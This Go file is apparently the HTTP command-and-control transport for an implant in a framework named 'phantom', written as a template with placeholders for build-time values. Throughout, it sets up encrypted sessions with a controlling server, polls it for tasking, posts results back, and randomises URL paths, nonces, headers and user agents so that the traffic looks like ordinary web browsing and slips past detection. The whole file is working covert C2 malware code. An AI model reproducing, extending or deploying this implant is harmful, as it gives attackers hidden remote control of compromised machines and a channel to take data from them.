package httpclient



import (
	"bytes"
	"context"
	"errors"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"path"
	"strconv"
	"strings"
	"sync"
	"time"

	"log"


	"github.com/cryptdefender3232/phantom/implant/phantom/cryptography"
	"github.com/cryptdefender3232/phantom/implant/phantom/encoders"
	"github.com/cryptdefender3232/phantom/implant/phantom/util"
	pb "github.com/cryptdefender3232/phantom/protobuf/phantompb"
	"google.golang.org/protobuf/proto"
)

var (
	goHTTPDriver = "go"

	userAgent          = "{{GenerateUserAgent}}"
	NonceQueryArgChars = "{{.HTTPC2ImplantConfig.NonceQueryArgChars}}"
	NonceQueryLength   = "{{.HTTPC2ImplantConfig.NonceQueryLength}}"
	NonceMode          = "{{.HTTPC2ImplantConfig.NonceMode}}"

	ErrClosed                             = errors.New("http session closed")
	ErrStatusCodeUnexpected               = errors.New("unexpected http response code")
	TimeDelta               time.Duration = 0
)

func SetNonceQueryArgChars(queryArgs string) {
	NonceQueryArgChars = queryArgs
}


type HTTPOptions struct {
	Driver               string
	NetTimeout           time.Duration
	TlsTimeout           time.Duration
	PollTimeout          time.Duration
	MaxErrors            int
	ForceHTTP            bool
	NoFallback           bool
	DisableUpgradeHeader bool
	HostHeader           string

	ProxyConfig   string
	ProxyUsername string
	ProxyPassword string
	AskProxyCreds bool
}

func ParseHTTPOptions(c2URI *url.URL) *HTTPOptions {
	netTimeout, err := time.ParseDuration(c2URI.Query().Get("net-timeout"))
	if err != nil {
		netTimeout = time.Duration(30 * time.Second)
	}
	tlsTimeout, err := time.ParseDuration(c2URI.Query().Get("tls-timeout"))
	if err != nil {
		tlsTimeout = time.Duration(30 * time.Second)
	}
	pollTimeout, err := time.ParseDuration(c2URI.Query().Get("poll-timeout"))
	if err != nil {
		pollTimeout = time.Duration(30 * time.Second)
	}
	maxErrors, err := strconv.Atoi(c2URI.Query().Get("max-errors"))
	if err != nil || maxErrors < 0 {
		maxErrors = 10
	}
	driverName := strings.TrimSpace(strings.ToLower(c2URI.Query().Get("driver")))
	if driverName == "" {
		driverName = goHTTPDriver
	}

	return &HTTPOptions{
		Driver:               driverName,
		NetTimeout:           netTimeout,
		TlsTimeout:           tlsTimeout,
		PollTimeout:          pollTimeout,
		MaxErrors:            maxErrors,
		ForceHTTP:            c2URI.Query().Get("force-http") == "true",
		NoFallback:           c2URI.Query().Get("no-fallback") == "true",
		DisableUpgradeHeader: c2URI.Query().Get("disable-upgrade-header") == "true",
		HostHeader:           c2URI.Query().Get("host-header"),

		ProxyConfig:   c2URI.Query().Get("proxy"),
		ProxyUsername: c2URI.Query().Get("proxy-username"),
		ProxyPassword: c2URI.Query().Get("proxy-password"),
		AskProxyCreds: c2URI.Query().Get("ask-proxy-creds") == "true",
	}
}

func HTTPStartSession(address string, pathPrefix string, opts *HTTPOptions) (*PhantomHTTPClient, error) {
	var client *PhantomHTTPClient
	var err error
	if !opts.ForceHTTP {
		client = httpsClient(address, opts)
		client.Options = opts
		client.PathPrefix = pathPrefix
		err = client.SessionInit()
		if err == nil {
			return client, nil
		}
	}
	if (err != nil && !opts.NoFallback) || opts.ForceHTTP {
		if strings.HasSuffix(address, ":443") {
			address = fmt.Sprintf("%s:80", address[:len(address)-4])
		}

		client = httpClient(address, opts)
		client.Options = opts
		client.PathPrefix = pathPrefix
		err = client.SessionInit()
		if err != nil {
			return nil, err
		}
	}
	return client, nil
}

type HTTPDriver interface {
	Do(*http.Request) (*http.Response, error)
}

type PhantomHTTPClient struct {
	Origin     string
	PathPrefix string
	driver     HTTPDriver
	ProxyURL   string
	SessionCtx *cryptography.CipherContext
	SessionID  string
	pollCancel context.CancelFunc
	pollMutex  *sync.Mutex
	Closed     bool

	Options *HTTPOptions
}

func (s *PhantomHTTPClient) SessionInit() error {
	sKey := cryptography.RandomSymmetricKey()
	s.SessionCtx = cryptography.NewCipherContext(sKey)
	httpSessionInit := &pb.HTTPSessionInit{Key: sKey[:]}
	data, _ := proto.Marshal(httpSessionInit)

	encryptedSessionInit, err := cryptography.AgeKeyExToServer(data)
	if err != nil {
		log.Printf("Nacl encrypt failed %v", err)
		return err
	}
	err = s.establishSessionID(encryptedSessionInit)
	if err != nil {
		return err
	}
	return nil
}

func (s *PhantomHTTPClient) NonceQueryArgument(uri *url.URL, value uint64) *url.URL {
	argValue := fmt.Sprintf("%d", value)
	for i := 0; i < util.Intn(3); i++ {
		index := util.Intn(len(argValue))
		char := string(NonceQueryArgChars[util.Intn(len(NonceQueryArgChars))])
		argValue = argValue[:index] + char + argValue[index:]
	}

	if NonceMode == "UrlParam" {
		values := uri.Query()
		var key string
		length, _ := strconv.Atoi(NonceQueryLength)
		for i := 0; i < length; i++ {
			key += string(NonceQueryArgChars[util.Intn(len(NonceQueryArgChars))])
		}

		values.Add(string(key), argValue)
		uri.RawQuery = values.Encode()
		return uri
	} else {
		segments := strings.Split(uri.Path, "/")
		extension := path.Ext(segments[len(segments)-1])
		index := util.Intn(len(segments))
		segments[index] = argValue
		if index == len(segments)-1 {
			segments[index] += extension
		}
		uri.Path = strings.Join(segments, "/")
		return uri
	}
}

func (s *PhantomHTTPClient) OTPQueryArgument(uri *url.URL, value string) *url.URL {
	values := uri.Query()
	key1 := NonceQueryArgChars[util.Intn(len(NonceQueryArgChars))]
	key2 := NonceQueryArgChars[util.Intn(len(NonceQueryArgChars))]
	for i := 0; i < util.Intn(3); i++ {
		index := util.Intn(len(value))
		char := string(NonceQueryArgChars[util.Intn(len(NonceQueryArgChars))])
		value = value[:index] + char + value[index:]
	}
	values.Add(string([]byte{key1, key2}), value)
	uri.RawQuery = values.Encode()
	return uri
}

func (s *PhantomHTTPClient) newHTTPRequest(method string, uri *url.URL, body io.Reader) *http.Request {
	req, _ := http.NewRequest(method, uri.String(), body)
	if s.Options.HostHeader != "" {
		req.Host = s.Options.HostHeader
	}
	req.Header.Set("User-Agent", userAgent)
	if uri.Scheme == "http" && !s.Options.DisableUpgradeHeader {
		req.Header.Set("Upgrade-Insecure-Requests", "1")
	}

	type nameValueProbability struct {
		Name        string
		Value       string
		Probability string
		Method      string
	}

	extraHeaders := []nameValueProbability{
		{
			Name:        "{{$header.Name}}",
			Value:       "{{$header.Value}}",
			Probability: "{{$header.Probability}}",
			Method:      "{{$header.Method}}",
		},
	}

	for _, header := range extraHeaders {

		if len(header.Method) > 0 && header.Method != method {
			continue
		}
		log.Printf("Rolling to add HTTP header '%s: %s' (%s)", header.Name, header.Value, header.Probability)
		probability, _ := strconv.Atoi(header.Probability)
		if 0 < probability {
			roll := util.Intn(99) + 1
			if probability < roll {
				continue
			}
		}
		req.Header.Set(header.Name, header.Value)
	}

	extraURLParams := []nameValueProbability{
		{
			Name:        "{{$param.Name}}",
			Value:       "{{$param.Value}}",
			Probability: "{{$param.Probability}}",
			Method:      "{{$param.Method}}",
		},
	}
	queryParams := req.URL.Query()
	for _, param := range extraURLParams {
		if len(param.Method) > 0 && param.Method != method {
			continue
		}
		probability, _ := strconv.Atoi(param.Probability)
		if 0 < probability {
			roll := util.Intn(99) + 1
			if probability < roll {
				continue
			}
		}
		queryParams.Set(param.Name, param.Value)
	}
	req.URL.RawQuery = queryParams.Encode()
	return req
}

func (s *PhantomHTTPClient) DoPoll(req *http.Request) (*http.Response, []byte, error) {
	s.pollMutex.Lock()
	ctx, cancel := context.WithCancel(req.Context())
	s.pollCancel = cancel
	defer func() {
		if s.pollCancel != nil {
			log.Printf("Cancelling poll context")
			s.pollCancel()
		}
		s.pollCancel = nil
		s.pollMutex.Unlock()
	}()

	done := make(chan error)
	var resp *http.Response
	var data []byte
	var err error
	go func() {
		resp, err = s.driver.Do(req.WithContext(ctx))
		select {
		case <-ctx.Done():
			done <- ctx.Err()
		case <-time.After(s.Options.PollTimeout):
			log.Printf("[http] poll timeout error!")
			done <- http.ErrHandlerTimeout
		default:
			if err == nil && resp != nil {
				data, err = io.ReadAll(resp.Body)
				defer resp.Body.Close()
			}
			if err != nil {
				log.Printf("[http] poll failed to read all response: %s", err)
			}
			done <- err
		}
	}()
	return resp, data, <-done
}

func (s *PhantomHTTPClient) establishSessionID(sessionInit []byte) error {
	nonce, encoder := encoders.RandomEncoder(0)
	payload, _ := encoder.Encode(sessionInit)
	reqBody := bytes.NewReader(payload)

	uri := s.startSessionURL()
	s.NonceQueryArgument(uri, nonce)

	req := s.newHTTPRequest(http.MethodPost, uri, reqBody)
	log.Printf("[http] POST -> %s (%d bytes)", uri, len(sessionInit))

	resp, err := s.driver.Do(req)
	if err != nil {
		log.Printf("[http] http response error: %s", err)
		return err
	}
	if resp.StatusCode != http.StatusOK {
		serverDateHeader := resp.Header.Get("Date")
		if serverDateHeader != "" {
			curTime := time.Now().UTC()
			serverTime, err := time.Parse(time.RFC1123, serverDateHeader)
			if err == nil {
				TimeDelta = serverTime.UTC().Sub(curTime)
			}
		}
		log.Printf("[http] non-200 response (%d): %v", resp.StatusCode, resp)
		return errors.New("send failed")
	}
	respData, err := io.ReadAll(resp.Body)
	if err != nil {
		log.Printf("[http] response read error: %s", err)
		return err
	}
	defer resp.Body.Close()
	data, err := encoder.Decode(respData)
	if err != nil {
		log.Printf("[http] response decoder failure: %s", err)
		return err
	}
	sessionID, err := s.SessionCtx.Decrypt(data)
	if err != nil {
		log.Printf("[http] response decrypt failure: %s", err)
		return err
	}
	s.SessionID = string(sessionID)
	log.Printf("[http] New session id: %v", s.SessionID)
	return nil
}

func (s *PhantomHTTPClient) ReadEnvelope() (*pb.Envelope, error) {
	if s.Closed {
		return nil, ErrClosed
	}
	if s.SessionID == "" {
		return nil, errors.New("no session")
	}
	uri := s.parseSegments()
	nonce, encoder := encoders.RandomEncoder(0)
	s.NonceQueryArgument(uri, nonce)
	req := s.newHTTPRequest(http.MethodGet, uri, nil)
	log.Printf("[http] GET -> %s", req.URL)
	resp, rawRespData, err := s.DoPoll(req)
	if err != nil {
		log.Printf("[http] GET failed %v", err)
		return nil, err
	}
	if resp.StatusCode == http.StatusForbidden {
		log.Printf("Server responded with invalid session for %v", s.SessionID)
		return nil, errors.New("invalid session")
	}
	if resp.StatusCode == http.StatusNoContent {
		return nil, nil
	}
	if resp.StatusCode == http.StatusOK {
		var body []byte
		if 0 < len(rawRespData) {
			body, err = encoder.Decode(rawRespData)
			if err != nil {
				log.Printf("[http] Decoding failed %s", err)
				return nil, err
			}
		}
		plaintext, err := s.SessionCtx.Decrypt(body)
		if err != nil {
			return nil, err
		}
		envelope := &pb.Envelope{}
		err = proto.Unmarshal(plaintext, envelope)
		if err != nil {
			return nil, err
		}
		return envelope, nil
	}

	log.Printf("[http] Unexpected status code %v", resp)
	return nil, ErrStatusCodeUnexpected
}

func (s *PhantomHTTPClient) WriteEnvelope(envelope *pb.Envelope) error {
	if s.Closed {
		return ErrClosed
	}
	data, err := proto.Marshal(envelope)
	if err != nil {
		log.Printf("[http] failed to encode request: %s", err)
		return err
	}
	if s.SessionID == "" {
		return errors.New("no session")
	}
	reqData, err := s.SessionCtx.Encrypt(data)
	if err != nil {
		log.Printf("[http] failed to encrypt request: %s", err)
		return err
	}

	uri := s.parseSegments()
	nonce, encoder := encoders.RandomEncoder(len(reqData))
	s.NonceQueryArgument(uri, nonce)
	encodedValue, _ := encoder.Encode(reqData)
	reader := bytes.NewReader(encodedValue)

	log.Printf("[http] POST -> %s (%d bytes)", uri, len(reqData))

	req := s.newHTTPRequest(http.MethodPost, uri, reader)
	resp, err := s.driver.Do(req)
	log.Printf("[http] POST request completed")
	if err != nil {
		log.Printf("[http] request failed %v", err)
		return err
	}
	if resp.StatusCode != http.StatusAccepted {
		log.Printf("[http] non-202 response (%d): %v", resp.StatusCode, resp)
		return ErrStatusCodeUnexpected
	}
	return nil
}

func (s *PhantomHTTPClient) CloseSession() error {
	if s.Closed {
		return nil
	}
	if s.SessionID == "" {
		return errors.New("no session")
	}
	s.Closed = true

	s.pollMutex.Lock()
	defer s.pollMutex.Unlock()
	if s.pollCancel != nil {
		s.pollCancel()
	}
	s.pollCancel = nil

	uri := s.parseSegments()
	nonce, _ := encoders.RandomEncoder(0)
	s.NonceQueryArgument(uri, nonce)
	req := s.newHTTPRequest(http.MethodGet, uri, nil)
	log.Printf("[http] GET -> %s", uri)
	resp, err := s.driver.Do(req)
	if err != nil {
		log.Printf("[http] GET failed %v", err)
		return err
	}
	if resp.StatusCode != http.StatusAccepted {
		log.Printf("[http] non-202 response (%d): %v", resp.StatusCode, resp)
		return errors.New("{{if .Config.Debug}}HTTP close failed (non-200 resp){{end}}")
	}
	log.Printf("[http] session closed")
	return nil
}

func (s *PhantomHTTPClient) pathJoinURL(segments []string) string {
	for index, segment := range segments {
		segments[index] = url.PathEscape(segment)
	}
	if s.PathPrefix != "" && s.PathPrefix != "/" {
		segments = append([]string{s.PathPrefix}, segments...)
	}
	return strings.Join(segments, "/")
}

func (s *PhantomHTTPClient) parseSegments() *url.URL {
	curl, _ := url.Parse(s.Origin)
	var (
		files      []string
		paths      []string
		extensions []string
	)

	files = append(files, "{{.Value}}")
	paths = append(paths, "{{.Value}}")

	extensions = append(extensions, "{{$extension}}")

	curl.Path = s.pathJoinURL(s.randomPath(paths, files, extensions))

	return curl
}

func (s *PhantomHTTPClient) startSessionURL() *url.URL {
	curl := s.parseSegments()
	return curl
}

func (s *PhantomHTTPClient) randomPath(segments []string, filenames []string, exts []string) []string {
	genSegments := []string{}
	if 0 < len(segments) {
		min, _ := strconv.Atoi("{{.HTTPC2ImplantConfig.MinPathLength}}")
		max, _ := strconv.Atoi("{{.HTTPC2ImplantConfig.MaxPathLength}}")
		n := util.Intn(max-min+1) + min
		for range n {
			seg := segments[util.Intn(len(segments))]
			genSegments = append(genSegments, seg)
		}
	}
	filename := filenames[util.Intn(len(filenames))]
	ext := exts[util.Intn(len(exts))]

	log.Printf("[http] segments = %v, filename = %s, ext = %s", genSegments, filename, ext)
	if ext != "" {
		genSegments = append(genSegments, fmt.Sprintf("%s.%s", filename, ext))
	}
	return genSegments
}


func httpClient(address string, opts *HTTPOptions) *PhantomHTTPClient {
	origin := fmt.Sprintf("http://%s", address)
	driver, err := GetHTTPDriver(origin, false, opts)
	if err != nil {
		log.Printf("[http] failed to initialize driver: %v", err)
		return nil
	}
	client := &PhantomHTTPClient{
		Origin:    origin,
		driver:    driver,
		pollMutex: &sync.Mutex{},
		Closed:    false,
		Options:   opts,
	}
	return client
}

func httpsClient(address string, opts *HTTPOptions) *PhantomHTTPClient {
	origin := fmt.Sprintf("https://%s", address)
	driver, err := GetHTTPDriver(origin, true, opts)
	if err != nil {
		log.Printf("[http] failed to initialize driver: %v", err)
		return nil
	}
	client := &PhantomHTTPClient{
		Origin:    origin,
		driver:    driver,
		pollMutex: &sync.Mutex{},
		Closed:    false,
		Options:   opts,
	}
	return client
}

